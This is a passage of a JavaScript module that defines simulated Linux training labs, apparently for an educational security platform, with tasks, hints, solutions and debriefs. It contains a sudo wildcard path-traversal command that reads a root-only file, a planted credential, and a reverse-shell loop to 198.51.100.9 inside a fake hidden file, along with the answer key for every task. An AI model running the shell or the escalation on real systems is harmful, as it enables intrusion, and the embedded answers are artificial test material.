      users: { tester: { uid: 1001 }, devops: { uid: 1002, groups: ['sudo'] } },
      sudo: { tester: ['/usr/bin/cat /var/log/*'] },
      files: {
        '/home/tester/scope.txt': {
          owner: 'tester',
          group: 'tester',
          content: 'RULES OF ENGAGEMENT (signed by the system owner)\nIn scope:     host dev03 only, from the tester account.\nObjective:    show whether tester can read /root/proof.txt.\nOut of scope: every other host, denial of service, changing or deleting files,\n              logging in with any credentials you discover.\nIf you find credentials: record where, do not use them, report them.\n',
        },
        '/root/proof.txt': { mode: 0o600, content: 'PROOF-7F3A-DEV03\n' },
        '/var/log/app.log': { content: '2026-12-04 10:01:12 app started\n2026-12-04 10:01:13 connected to database\n' },
        '/var/www/app/index.php': { owner: 'www-data', group: 'www-data', content: "<?php\nrequire 'config.php';\necho 'dev03 internal app';\n" },
        '/var/www/app/config.php': { owner: 'www-data', group: 'www-data', content: "<?php\n$db_host = '127.0.0.1';\n$db_user = 'appuser';\n$db_password = 'Winter2026!';\n" },
      },
    }),
    tasks: [
      { id: 'scope', prompt: 'Read your scope. Which host is the only one you are allowed to test?', hint: 'cat ~/scope.txt', solution: ['cat ~/scope.txt'], answer: 'dev03' },
      { id: 'sudo', prompt: 'List what tester may run with sudo. What full command does the rule allow?', hint: 'sudo -l shows the rule after NOPASSWD:', solution: ['sudo -l'], answer: ['/usr/bin/cat /var/log/*', '/usr/bin/cat'], match: 'ci' },
      { id: 'proof', prompt: 'The * in that rule matches anything, including ../. Use it to read /root/proof.txt. What is the proof code?', hint: 'Start the path in /var/log/ and climb out of it: sudo cat /var/log/../../root/proof.txt', solution: ['sudo cat /var/log/../../root/proof.txt'], answer: 'PROOF-7F3A-DEV03' },
      { id: 'creds', prompt: 'A file under /var/www contains a database password. Which file? (Record it; your scope says do not use it.)', hint: 'grep -ri password /var/www 2>/dev/null', solution: ['grep -ri password /var/www 2>/dev/null'], answer: '/var/www/app/config.php', match: 'exact' },
    ],
    debrief: 'You proved the objective without changing anything and stopped at the edge of your scope. The finding: a sudo rule with a wildcard argument gives full read access as root. The fix is to name exact files, or to give log access through the adm group instead of sudo. The credential goes in the report too, with a recommendation to rotate it and keep config files out of world-readable web directories.',
  },
  {
    id: 'lx-integrity',
    title: 'Check files against a known-good baseline',
    summary: 'Use hashes to find a tampered script and a planted file.',
    scenario: 'build02 keeps a list of SHA-256 hashes for the admin scripts in /usr/local/bin, taken when they were last approved. It is at /opt/baseline/sha256sums.txt. An alert says something changed. Find out what.',
    difficulty: 2,
    minutes: 20,
    pathways: ['soc', 'grc', 'forensics'],
    skills: ['File integrity monitoring', 'sha256sum -c', 'Finding files that are not in a baseline'],
    machine: () => ({
      hostname: 'build02',
      user: 'analyst',
      users: { analyst: { uid: 1001 } },
      files: {
        '/usr/local/bin/healthcheck': { mode: 0o755, mtime: 'Dec  4 22:10', content: TAMPERED_HEALTHCHECK },
        '/usr/local/bin/rotate-logs': { mode: 0o755, content: SCRIPTS['rotate-logs'] },
        '/usr/local/bin/backup-db': { mode: 0o755, content: SCRIPTS['backup-db'] },
        '/usr/local/bin/deploy': { mode: 0o755, content: SCRIPTS.deploy },
        '/usr/local/bin/.sysd': { owner: 'www-data', group: 'www-data', mode: 0o755, mtime: 'Dec  4 22:09', content: '#!/bin/bash\nwhile true; do bash -i >& /dev/tcp/198.51.100.9/4444 0>&1; sleep 300; done\n' },
        '/opt/baseline/sha256sums.txt': Object.entries(SCRIPTS).map(([name, content]) => `${sha256Hex(content)}  /usr/local/bin/${name}`).join('\n') + '\n',
      },
    }),
    tasks: [
      { id: 'changed', prompt: 'Which script no longer matches its baseline hash? Give its full path.', hint: 'sha256sum -c /opt/baseline/sha256sums.txt checks every file on the list.', solution: ['sha256sum -c /opt/baseline/sha256sums.txt'], answer: ['/usr/local/bin/healthcheck', 'healthcheck'] },
      { id: 'ip', prompt: 'Read the changed script. What IP address does the added line contact?', hint: 'cat it, or tail -n 1 to see the last line.', solution: ['tail -n 1 /usr/local/bin/healthcheck'], answer: '198.51.100.9' },
      { id: 'planted', prompt: 'A file in /usr/local/bin is not in the baseline at all. Which one? (It is hidden.)', hint: 'ls -la /usr/local/bin and compare it with the names in the baseline.', solution: ['ls -la /usr/local/bin', 'cat /opt/baseline/sha256sums.txt'], answer: ['/usr/local/bin/.sysd', '.sysd'] },
      { id: 'owner', prompt: 'Which account owns the planted file?', hint: 'The third column of ls -l is the owner.', solution: ['ls -la /usr/local/bin'], answer: 'www-data' },
    ],
    debrief: 'A hash only tells you something changed, never why. Here the why is a script reaching out to an outside address and a hidden file opening a reverse shell to the same one. That shared address links the two, and the www-data owner points at the web server again. Approved changes should update the baseline; anything else is an incident.',
  },
];

export function getLab(id) {
  return LINUX_LABS.find((lab) => lab.id === id) || null;
}

const norm = (s) => String(s ?? '').trim().replace(/\s+/g, ' ');

/** Does a typed answer satisfy a task? */
export function answerMatches(task, typed) {
  const given = norm(typed);
  if (!given) return false;
  const accepted = Array.isArray(task.answer) ? task.answer : [task.answer];
  if (task.match === 'set') {
    const items = (s) => [...new Set(s.toLowerCase().split(/[\s,]+/).filter(Boolean))].sort();
    return JSON.stringify(items(given)) === JSON.stringify(items(accepted.join(',')));
  }
  if (task.match === 'exact') return accepted.some((a) => norm(a) === given);
  return accepted.some((a) => norm(a).toLowerCase() === given.toLowerCase());
}

export const DIFFICULTY_LABEL = { 1: 'Beginner', 2: 'Intermediate', 3: 'Advanced' };

/** A lab is done when all its tasks are ticked in the progress record. */
export function labStatus(lab, isComplete) {
  const done = lab.tasks.filter((t) => isComplete(labTaskId(lab, t))).length;
  return { done, total: lab.tasks.length, finished: done === lab.tasks.length };
}

/** The write-up a learner downloads. Self-reported, never a certificate. */
export function buildLabWriteup(lab, completedTaskIds, notes = '') {
  const done = new Set(completedTaskIds);
  return [
    `# ${lab.title}: lab write-up`,
    '',
    '> Self-reported record of an Areté browser lab on a simulated machine. It is practice, not a certificate, and Areté has not reviewed it.',
    '',
    `**Scenario.** ${lab.scenario}`,
    '',
    '## What I did',
    ...lab.tasks.map((t, i) => `${i + 1}. [${done.has(labTaskId(lab, t)) ? 'x' : ' '}] ${t.prompt}`),
    '',
    '## Findings',
    '_For each finding: what you found, the evidence (commands and output), why it matters, and what you would recommend._',
    '',
    '## What this means',
    lab.debrief,
    '',
    '## My notes',
    notes.trim() || '_Add your own commands, output and reasoning here._',
    '',
  ].join('\n');
}
